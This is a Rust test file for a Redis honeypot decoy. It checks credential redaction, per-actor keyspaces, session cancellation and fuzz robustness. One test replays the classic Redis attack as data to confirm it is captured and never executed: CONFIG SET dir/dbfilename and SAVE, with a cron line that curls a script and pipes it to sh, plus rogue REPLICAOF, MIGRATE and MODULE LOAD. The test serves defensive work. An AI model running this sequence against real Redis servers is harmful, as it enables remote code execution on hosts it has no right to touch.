#![cfg(feature = "svc-redis")]
//! End-to-end tests of the `svc-redis` service: a decoy with a Redis surface on a farm node,
//! reached over TCP (port 0) or the in-memory frontend.

use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::sync::Arc;
use std::sync::atomic::{AtomicU32, Ordering};
use std::time::Duration;

use proptest::prelude::*;
use proptest::test_runner::{Config, TestCaseError, TestRunner};
use rsh_farm::NodeConfig;
use rsh_farm::frontend::channel::ChannelFrontend;
use rsh_proto_redis::resp::Value;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};

use crate::common::*;
use crate::svc_redis_support::*;

async fn connect(farm: &Farm) -> Resp<TcpStream> {
    let addr = farm.addr(DECOY_IP, REDIS_PORT);
    let s = TcpStream::connect(addr)
        .await
        .unwrap_or_else(|e| panic!("connect {addr}: {e}"));
    Resp::new(s)
}

async fn channel_farm(front: Arc<ChannelFrontend>) -> Farm {
    Farm::start(FarmOpts {
        frontend: Some(front),
        configure: Some(Box::new(|c: &mut NodeConfig, _| {
            configure_redis(c, Some(ALPHA_SERVICE))
        })),
        decoys_from: Some(Box::new(|f: &Fleet| {
            vec![f.decoy_with(&f.decoy, DECOY_IP, vec![redis_surface()])]
        })),
        ..FarmOpts::default()
    })
    .await
}

fn peer(last: u8, port: u16) -> SocketAddr {
    SocketAddr::new(IpAddr::V4(Ipv4Addr::new(198, 51, 100, last)), port)
}

fn dump(v: &[&serde_json::Value]) -> String {
    v.iter()
        .map(|e| e.to_string())
        .collect::<Vec<_>>()
        .join("\n")
}

fn raw_payloads(farm: &Farm) -> Vec<String> {
    farm.publisher
        .messages()
        .iter()
        .map(|m| String::from_utf8_lossy(&m.payload).into_owned())
        .collect()
}

/// A length limit keeps no start of a honey password: the engine cuts arguments at 256 bytes,
/// and nothing of the password within them may be left, as text or in hexadecimal.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_cut_argument_keeps_no_start_of_a_honey_password() {
    let mut farm = redis_farm(ALPHA_SERVICE).await;
    let mut c = connect(&farm).await;
    let r = c.cmd(&["AUTH", HONEY.0, HONEY.1]).await;
    assert_eq!(text(&r), "OK", "{r:?}");
    // Six bytes of the password are within the limit.
    let filler = "x".repeat(256 - 6);
    let long = format!("{filler}{}", HONEY.1);
    let _ = c.cmd(&["SET", "k", &long, "NX"]).await;
    let _ = c.cmd(&["EVAL", &long, "0"]).await;
    // Not UTF-8: recorded in hexadecimal.
    let binary = [b"\xff".as_slice(), HONEY.1.as_bytes()].concat();
    let _ = c.cmd_bytes(&[b"SET", b"b", &binary]).await;
    drop(c);
    let v = farm.wait_summaries(1).await;
    assert_events_valid(&v);
    let hexed: String = HONEY
        .1
        .bytes()
        .take(6)
        .map(|b| format!("{b:02x}"))
        .collect();
    let mut seen = 0;
    for p in farm.publisher.messages() {
        let p = String::from_utf8_lossy(&p.payload).into_owned();
        seen += usize::from(p.contains("xxxxxxxx"));
        assert!(!p.contains(&HONEY.1[..6]), "{p}");
        assert!(!p.contains(&hexed), "{p}");
    }
    assert!(seen >= 2, "the commands were not reported");
    farm.stop().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn authentication_commands_info_and_events() {
    let mut farm = redis_farm(ALPHA_SERVICE).await;
    let mut c = connect(&farm).await;

    // The persona requires a password: its NOAUTH wording, not a constant of the service.
    let r = c.cmd(&["PING"]).await;
    assert_eq!(text(&r), "NOAUTH alpha wants a password first");
    let r = c.cmd(&["AUTH", "wrong-pass"]).await;
    assert_eq!(text(&r), "WRONGPASS alpha rejects that user or password");
    // A password of an account that does not serve redis is refused, and redacted.
    let r = c.cmd(&["AUTH", TDS_ONLY.0, TDS_ONLY.1]).await;
    assert!(is_error(&r), "{r:?}");
    let r = c.cmd(&["AUTH", HONEY.0, HONEY.1]).await;
    assert_eq!(text(&r), "OK");
    let r = c
        .cmd(&["HELLO", "3", "AUTH", HONEY.0, HONEY.1, "SETNAME", "probe-1"])
        .await;
    assert!(matches!(r, Value::Map(_)), "{r:?}");

    // INFO built from the persona and the decoy's facts.
    let info = text(&c.cmd(&["INFO", "server"]).await);
    assert!(info.contains("alpha_version:0.9.1-alpha"), "{info}");
    assert!(
        info.contains("os:Linux 5.4.0-illustrative x86_64"),
        "{info}"
    );
    assert!(
        info.contains("executable:/opt/illustrative-kv/bin/kv-server"),
        "{info}"
    );
    let run_id = info
        .lines()
        .find_map(|l| l.strip_prefix("run_id:"))
        .unwrap_or_else(|| panic!("{info}"))
        .trim()
        .to_owned();
    assert_eq!(run_id.len(), 40, "{info}");
    assert!(run_id.bytes().all(|b| b.is_ascii_hexdigit()), "{info}");

    // CONFIG GET, the seed, writes, the persona's wording for the rest.
    let r = c.cmd(&["CONFIG", "GET", "dir"]).await;
    assert!(format!("{r:?}").contains("/var/lib/alpha-kv"), "{r:?}");
    assert_eq!(text(&c.cmd(&["GET", "user:1001"]).await), "alice");
    assert_eq!(text(&c.cmd(&["SET", "k1", "v1"]).await), "OK");
    assert_eq!(text(&c.cmd(&["GET", "k1"]).await), "v1");
    let r = c.cmd(&["FROBNICATE", "x"]).await;
    assert!(
        text(&r).starts_with("ERR alpha: no command 'FROBNICATE'"),
        "{r:?}"
    );
    // Inline commands and a pipeline.
    c.send_raw(b"PING\r\nECHO hi\r\n").await;
    assert_eq!(text(&c.reply().await), "PONG");
    assert_eq!(text(&c.reply().await), "hi");
    drop(c);

    let events = farm.wait_summaries(1).await;
    assert_events_valid(&events);
    let creds = of_dataset(&events, "rshoney.credential");
    assert_eq!(creds.len(), 4, "{}", dump(&creds));
    let results: Vec<&str> = creds
        .iter()
        .filter_map(|e| str_at(e, "/rshoney/credential/result"))
        .collect();
    assert_eq!(
        results,
        vec!["rejected", "rejected", "accepted", "accepted"],
        "{}",
        dump(&creds)
    );
    for e in &creds[1..] {
        assert_eq!(
            str_at(e, "/rshoney/credential/secret/state"),
            Some("redacted"),
            "{e}"
        );
    }
    assert_eq!(
        str_at(creds[0], "/rshoney/credential/secret/state"),
        Some("clear"),
        "{}",
        creds[0]
    );
    // No account password anywhere in what the node published.
    for p in raw_payloads(&farm) {
        assert!(!p.contains(HONEY.1), "{p}");
        assert!(!p.contains(TDS_ONLY.1), "{p}");
    }
    // Every command is an event, with its name as sent.
    for name in [
        "PING",
        "AUTH",
        "HELLO",
        "INFO",
        "CONFIG",
        "GET",
        "SET",
        "FROBNICATE",
        "ECHO",
    ] {
        assert!(
            !db_commands(&events, name).is_empty(),
            "no db event for {name}"
        );
    }
    let auth = db_commands(&events, "AUTH");
    assert!(
        auth.iter()
            .all(|e| str_at(e, "/rshoney/db/statement").is_some_and(|s| s.contains("[redacted]"))),
        "{}",
        dump(&auth)
    );
    let set = db_commands(&events, "SET");
    assert_eq!(
        str_at(set[0], "/rshoney/db/statement"),
        Some("SET k1 v1"),
        "{}",
        set[0]
    );
    let miss = db_commands(&events, "FROBNICATE");
    assert!(
        str_at(miss[0], "/rshoney/db/error_message").is_some_and(|m| m.contains("alpha")),
        "{}",
        miss[0]
    );
    let client = db_commands(&events, "client_info");
    assert!(
        client
            .iter()
            .any(|e| str_at(e, "/rshoney/db/application_name") == Some("probe-1")),
        "{}",
        dump(&client)
    );
    farm.stop().await;
}

/// No honey password reaches a published event or a TRACE log line, whichever command carries
/// it: AUTH (a guess that contains the password, another service's account, the right one),
/// HELLO, keys, values, CONFIG SET, a script, an unknown command named after it.
#[test]
fn honey_passwords_never_reach_an_event_or_a_log_line() {
    traced_test(|| async {
        let logs = TraceLogs::start();
        let mut farm = redis_farm(ALPHA_SERVICE).await;
        let mut c = connect(&farm).await;
        let guess = format!("{}-old", HONEY.1);
        assert!(is_error(&c.cmd(&["AUTH", &guess]).await));
        assert!(is_error(&c.cmd(&["AUTH", TDS_ONLY.0, TDS_ONLY.1]).await));
        assert_eq!(text(&c.cmd(&["AUTH", HONEY.0, HONEY.1]).await), "OK");
        let _ = c.cmd(&["HELLO", "3", "AUTH", HONEY.0, HONEY.1]).await;
        let key = format!("pw:{}", HONEY.1);
        let _ = c.cmd(&["SET", &key, TDS_ONLY.1]).await;
        let _ = c.cmd(&["GET", &key]).await;
        let _ = c.cmd(&["CONFIG", "SET", "requirepass", HONEY.1]).await;
        let script = format!("return '{}'", TDS_ONLY.1);
        let _ = c.cmd(&["EVAL", &script, "0"]).await;
        let _ = c.cmd(&["ECHO", HONEY.1]).await;
        let _ = c.cmd(&[&format!("X{}", HONEY.1), "now"]).await;
        drop(c);
        let _ = farm.wait_summaries(1).await;
        farm.stop().await;
        assert!(
            published_contains(&farm, "[redacted]"),
            "nothing was redacted"
        );
        assert_secrets_absent(&farm, &logs, &[HONEY.1, TDS_ONLY.1]);
    });
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn classic_attacks_are_captured_and_never_carried_out() {
    let mut farm = redis_farm(ALPHA_SERVICE).await;
    // A listener on the address the attacker names: it must never see a connection.
    let trap = TcpListener::bind("127.0.0.1:0")
        .await
        .unwrap_or_else(|e| panic!("{e}"));
    let trap_port = trap
        .local_addr()
        .unwrap_or_else(|e| panic!("{e}"))
        .port()
        .to_string();
    let host_file = std::env::temp_dir().join(format!("rsh-farm-dbb-{}.rdb", std::process::id()));
    let _ = std::fs::remove_file(&host_file);
    let file_name = host_file
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("x.rdb")
        .to_owned();

    let mut c = connect(&farm).await;
    assert_eq!(text(&c.cmd(&["AUTH", HONEY.1]).await), "OK");
    // The cron / authorized_keys write: CONFIG SET dir and dbfilename, then SAVE.
    assert_eq!(text(&c.cmd(&["CONFIG", "SET", "dir", "/tmp"]).await), "OK");
    assert_eq!(
        text(&c.cmd(&["CONFIG", "SET", "dbfilename", &file_name]).await),
        "OK"
    );
    let payload = "\n\n*/1 * * * * curl -fsSL http://192.0.2.99/x.sh | sh\n\n";
    assert_eq!(text(&c.cmd(&["SET", "x", payload]).await), "OK");
    assert_eq!(text(&c.cmd(&["SAVE"]).await), "OK");
    // Replication and migration to the trap address.
    assert_eq!(
        text(&c.cmd(&["REPLICAOF", "127.0.0.1", &trap_port]).await),
        "OK"
    );
    let r = c
        .cmd(&[
            "MIGRATE",
            "127.0.0.1",
            &trap_port,
            "x",
            "0",
            "1000",
            "AUTH",
            "s3cret",
        ])
        .await;
    assert!(is_error(&r), "{r:?}");
    // Modules, scripts and DEBUG: recorded, answered from the persona.
    let r = c.cmd(&["MODULE", "LOAD", "/tmp/exp.so"]).await;
    assert_eq!(text(&r), "ERR alpha: module could not be loaded");
    assert_eq!(text(&c.cmd(&["EVAL", "return 1", "0"]).await), "1");
    assert_eq!(text(&c.cmd(&["DEBUG", "SLEEP", "0"]).await), "OK");
    drop(c);

    let accepted = tokio::time::timeout(Duration::from_millis(1500), trap.accept()).await;
    assert!(
        accepted.is_err(),
        "the decoy connected to the named address"
    );
    assert!(!host_file.exists(), "a host file was written");

    let _ = farm.wait_summaries(1).await;
    let events = farm
        .wait_for("file event", |v| !of_dataset(v, "rshoney.file").is_empty())
        .await;
    assert_events_valid(&events);
    let files = of_dataset(&events, "rshoney.file");
    assert_eq!(files.len(), 1, "{}", dump(&files));
    let f = files[0];
    let path = format!("/tmp/{file_name}");
    assert_eq!(str_at(f, "/file/path"), Some(path.as_str()), "{f}");
    let sha = str_at(f, "/rshoney/artifact/object/sha256").unwrap_or_else(|| panic!("{f}"));
    let stored = farm
        .object(sha)
        .unwrap_or_else(|| panic!("object {sha} not stored"));
    assert!(stored.starts_with(b"REDIS0010"), "{stored:?}");
    assert!(
        stored
            .windows(payload.len())
            .any(|w| w == payload.as_bytes()),
        "the payload is not in the would-be file"
    );
    assert_eq!(anomalies(&events, "file_write_attempt").len(), 1);

    let outbound = of_dataset(&events, "rshoney.outbound");
    assert_eq!(outbound.len(), 2, "{}", dump(&outbound));
    for o in &outbound {
        assert_eq!(
            str_at(o, "/rshoney/outbound/verdict"),
            Some("denied"),
            "{o}"
        );
        assert_eq!(str_at(o, "/destination/ip"), Some("127.0.0.1"), "{o}");
    }
    assert_eq!(anomalies(&events, "replication_target").len(), 1);
    assert_eq!(anomalies(&events, "outbound_target").len(), 1);
    assert_eq!(anomalies(&events, "module_load").len(), 1);
    let scripts = of_dataset(&events, "rshoney.command");
    assert_eq!(scripts.len(), 1, "{}", dump(&scripts));
    assert_eq!(
        str_at(scripts[0], "/process/command_line"),
        Some("return 1"),
        "{}",
        scripts[0]
    );
    assert_eq!(
        str_at(scripts[0], "/rshoney/command/interface"),
        Some("lua")
    );
    // The password of the MIGRATE command is the attacker's own, for the attacker's target:
    // the engine reports it as a credential (nothing was checked, hence refused), once, and it
    // is in no other event (the command's arguments are redacted).
    let holding: Vec<String> = raw_payloads(&farm)
        .into_iter()
        .filter(|p| p.contains("s3cret"))
        .collect();
    assert_eq!(holding.len(), 1, "{holding:?}");
    let event: serde_json::Value =
        serde_json::from_str(&holding[0]).unwrap_or_else(|e| panic!("{e}"));
    assert_eq!(
        str_at(&event, "/event/dataset"),
        Some("rshoney.credential"),
        "{event}"
    );
    assert_eq!(
        str_at(&event, "/rshoney/credential/via"),
        Some("MIGRATE"),
        "{event}"
    );
    assert_eq!(
        str_at(&event, "/rshoney/credential/result"),
        Some("rejected"),
        "{event}"
    );
    farm.stop().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_descriptor_decides_what_the_client_sees() {
    let probe: &[u8] = b"*1\r\n$4\r\nPING\r\n*2\r\n$4\r\nAUTH\r\n$1\r\nx\r\n*1\r\n$4\r\nNOPE\r\n";
    let mut answers = Vec::new();
    for service in [ALPHA_SERVICE, BETA_SERVICE] {
        let mut farm = redis_farm(service).await;
        let mut c = connect(&farm).await;
        c.send_raw(probe).await;
        let mut raw = Vec::new();
        for _ in 0..3 {
            raw.extend(c.reply_raw().await.1);
        }
        drop(c);
        let events = farm.wait_summaries(1).await;
        // A persona without a password still reports the AUTH attempt.
        assert_eq!(
            of_dataset(&events, "rshoney.credential").len(),
            1,
            "{service}"
        );
        answers.push(String::from_utf8_lossy(&raw).into_owned());
        farm.stop().await;
    }
    assert_ne!(answers[0], answers[1]);
    assert!(answers[0].contains("alpha"), "{}", answers[0]);
    assert!(answers[1].contains("+PONG"), "{}", answers[1]);
    assert!(
        answers[1].contains("ERR beta: client sent AUTH but no password is set"),
        "{}",
        answers[1]
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_missing_descriptor_refuses_the_decoy_with_a_message() {
    let mut farm = Farm::start(FarmOpts {
        configure: Some(Box::new(|c: &mut NodeConfig, _| configure_redis(c, None))),
        ..FarmOpts::default()
    })
    .await;
    let decoy = farm
        .fleet
        .decoy_with(&farm.fleet.decoy2, DECOY2_IP, vec![redis_surface()]);
    let report = farm.apply(vec![decoy]).await;
    assert_eq!(report.failed.len(), 1, "{report:?}");
    assert!(
        report.failed[0].1.contains("redis/illustrative-gateway"),
        "{report:?}"
    );
    farm.stop().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn each_actor_keeps_a_private_keyspace() {
    let front = Arc::new(ChannelFrontend::new(64));
    let mut farm = channel_farm(front.clone()).await;
    let open = |p: SocketAddr| {
        let front = front.clone();
        async move {
            let io = front
                .connect(p, redis_ep(), 64 * 1024)
                .await
                .unwrap_or_else(|| panic!("redis not served"));
            let mut c = Resp::new(io);
            assert_eq!(text(&c.cmd(&["AUTH", HONEY.1]).await), "OK");
            c
        }
    };
    let mut a = open(peer(7, 40001)).await;
    assert_eq!(text(&a.cmd(&["SET", "mine", "secret-a"]).await), "OK");
    assert_eq!(text(&a.cmd(&["DEL", "user:1002"]).await), "1");
    // An overlapping session of the same actor sees the write live.
    let mut a2 = open(peer(7, 40002)).await;
    assert_eq!(text(&a2.cmd(&["GET", "mine"]).await), "secret-a");
    drop(a2);
    drop(a);
    let _ = farm.wait_summaries(2).await;

    // Another actor sees only the seed.
    let mut b = open(peer(8, 40003)).await;
    assert!(
        matches!(b.cmd(&["GET", "mine"]).await, Value::NullBulk),
        "B sees A's key"
    );
    assert_eq!(text(&b.cmd(&["GET", "user:1002"]).await), "bob");
    drop(b);

    // The first actor finds its keyspace again after a decoy rebuild (state store).
    let _ = farm.node().reload().await;
    let mut a3 = open(peer(7, 40004)).await;
    assert_eq!(text(&a3.cmd(&["GET", "mine"]).await), "secret-a");
    assert!(matches!(
        a3.cmd(&["GET", "user:1002"]).await,
        Value::NullBulk
    ));
    drop(a3);
    let events = farm.wait_summaries(4).await;
    assert!(anomalies(&events, "keyspace_not_saved").is_empty());
    assert!(anomalies(&events, "keyspace_not_loaded").is_empty());
    farm.stop().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn cancelling_ends_open_sessions_promptly() {
    let mut farm = redis_farm(ALPHA_SERVICE).await;
    let mut idle = connect(&farm).await;
    assert_eq!(text(&idle.cmd(&["AUTH", HONEY.1]).await), "OK");
    let mut subscriber = connect(&farm).await;
    assert_eq!(text(&subscriber.cmd(&["AUTH", HONEY.1]).await), "OK");
    let _ = subscriber.cmd(&["SUBSCRIBE", "news"]).await;
    let started = std::time::Instant::now();
    farm.node()
        .safety()
        .kill_decoy(farm.fleet.decoy.to_string(), "test");
    farm.node().sync_safety();
    assert!(
        idle.closed_within(Duration::from_secs(5)).await,
        "idle session survived"
    );
    assert!(
        subscriber.closed_within(Duration::from_secs(5)).await,
        "subscriber survived"
    );
    assert!(started.elapsed() < Duration::from_secs(5));
    let events = farm.wait_summaries(2).await;
    let reasons: Vec<&str> = summaries(&events)
        .iter()
        .filter_map(|e| str_at(e, "/rshoney/connection/close_reason"))
        .collect();
    assert!(
        reasons.iter().filter(|r| **r == "cancelled").count() == 2,
        "{reasons:?}"
    );
    farm.stop().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn redis_cli_when_available() {
    let Some(cli) = find_cli().await else {
        eprintln!(
            "skipping: no redis-cli on the PATH and no local {} image",
            redis_image()
        );
        return;
    };
    let mut farm = redis_farm(ALPHA_SERVICE).await;
    let port = farm.addr(DECOY_IP, REDIS_PORT).port();
    let (ok, out) = run_cli(
        &cli,
        port,
        &["--user", HONEY.0, "--pass", HONEY.1, "--no-auth-warning"],
        b"PING\nSET greeting hello\nGET greeting\nGET user:1001\nINFO server\n",
    )
    .await;
    assert!(ok, "{out}");
    assert!(out.contains("PONG"), "{out}");
    assert!(out.contains("hello"), "{out}");
    assert!(out.contains("alice"), "{out}");
    assert!(out.contains("os:Linux 5.4.0-illustrative"), "{out}");
    let (_, out3) = run_cli(
        &cli,
        port,
        &[
            "-3",
            "--user",
            HONEY.0,
            "--pass",
            HONEY.1,
            "--no-auth-warning",
        ],
        b"PING\nHGETALL settings\n",
    )
    .await;
    assert!(out3.contains("PONG"), "{out3}");
    assert!(out3.contains("theme"), "{out3}");
    let events = farm.wait_summaries(2).await;
    assert!(!db_commands(&events, "GET").is_empty());
    farm.stop().await;
}

fn input() -> impl Strategy<Value = Vec<u8>> {
    prop_oneof![
        proptest::collection::vec(any::<u8>(), 0..2048),
        proptest::collection::vec(any::<u8>(), 0..512).prop_map(|tail| [
            b"*2\r\n$4\r\nAUTH\r\n$13\r\nKv-Honey-2026\r\n".to_vec(),
            tail
        ]
        .concat()),
        proptest::collection::vec(any::<u8>(), 0..512).prop_map(|tail| [
            b"AUTH Kv-Honey-2026\r\nCONFIG SET dir /tmp\r\nSAVE\r\n*3\r\n$".to_vec(),
            tail
        ]
        .concat()),
        proptest::collection::vec(any::<u8>(), 0..512).prop_map(|tail| [
            b"*99999999\r\n".to_vec(),
            tail
        ]
        .concat()),
    ]
}

#[test]
fn arbitrary_bytes_never_panic_and_every_session_ends() {
    let rt = tokio::runtime::Builder::new_multi_thread()
        .worker_threads(4)
        .enable_all()
        .build()
        .unwrap_or_else(|e| panic!("{e}"));
    let front = Arc::new(ChannelFrontend::new(64));
    let mut farm = rt.block_on(channel_farm(front.clone()));
    let counter = AtomicU32::new(1);
    let mut runner = TestRunner::new(Config {
        cases: 48,
        failure_persistence: None,
        ..Config::default()
    });
    let result = runner.run(&input(), |bytes| {
        let n = counter.fetch_add(1, Ordering::SeqCst);
        let peer = SocketAddr::new(
            IpAddr::V4(Ipv4Addr::from(0x0a30_0000 + n)),
            u16::try_from(20_000 + n % 40_000).unwrap_or(20_000),
        );
        rt.block_on(async {
            let mut io = front
                .connect(peer, redis_ep(), 64 * 1024)
                .await
                .ok_or_else(|| TestCaseError::fail("endpoint not served"))?;
            let _ = io.write_all(&bytes).await;
            let _ = io.shutdown().await;
            let ended = tokio::time::timeout(Duration::from_secs(20), async {
                let mut buf = [0u8; 4096];
                loop {
                    match io.read(&mut buf).await {
                        Ok(0) | Err(_) => break,
                        Ok(_) => {}
                    }
                }
            })
            .await;
            prop_assert!(ended.is_ok(), "session did not end for {:?}", bytes);
            let ip = peer.ip().to_string();
            let mut found = false;
            for _ in 0..400 {
                let v = farm.event_values();
                if summaries(&v)
                    .iter()
                    .any(|e| str_at(e, "/source/ip") == Some(ip.as_str()))
                {
                    found = true;
                    break;
                }
                tokio::time::sleep(Duration::from_millis(25)).await;
            }
            prop_assert!(found, "no summary for {peer} after {:?}", bytes);
            Ok(())
        })
    });
    if let Err(e) = result {
        panic!("{e}");
    }

    // A flood far over the persona's query buffer and input bounds ends the session.
    rt.block_on(async {
        let p = SocketAddr::new(IpAddr::V4(Ipv4Addr::new(10, 40, 0, 1)), 30_000);
        let mut io = front
            .connect(p, redis_ep(), 64 * 1024)
            .await
            .unwrap_or_else(|| panic!("not served"));
        // One bulk argument announced at the limit and never finished, then more input.
        let _ = io.write_all(b"*1\r\n$1048576\r\n").await;
        let chunk = vec![b'A'; 64 * 1024];
        let wrote = tokio::time::timeout(Duration::from_secs(30), async {
            let mut total = 0usize;
            while total < 8 * 1024 * 1024 {
                if io.write_all(&chunk).await.is_err() {
                    break;
                }
                total += chunk.len();
            }
            total
        })
        .await;
        assert!(wrote.is_ok(), "the decoy stopped reading without closing");
        let ended = tokio::time::timeout(Duration::from_secs(20), async {
            let mut buf = [0u8; 4096];
            loop {
                match io.read(&mut buf).await {
                    Ok(0) | Err(_) => break,
                    Ok(_) => {}
                }
            }
        })
        .await;
        assert!(ended.is_ok(), "flooded session did not end");
        farm.stop().await;
    });
}
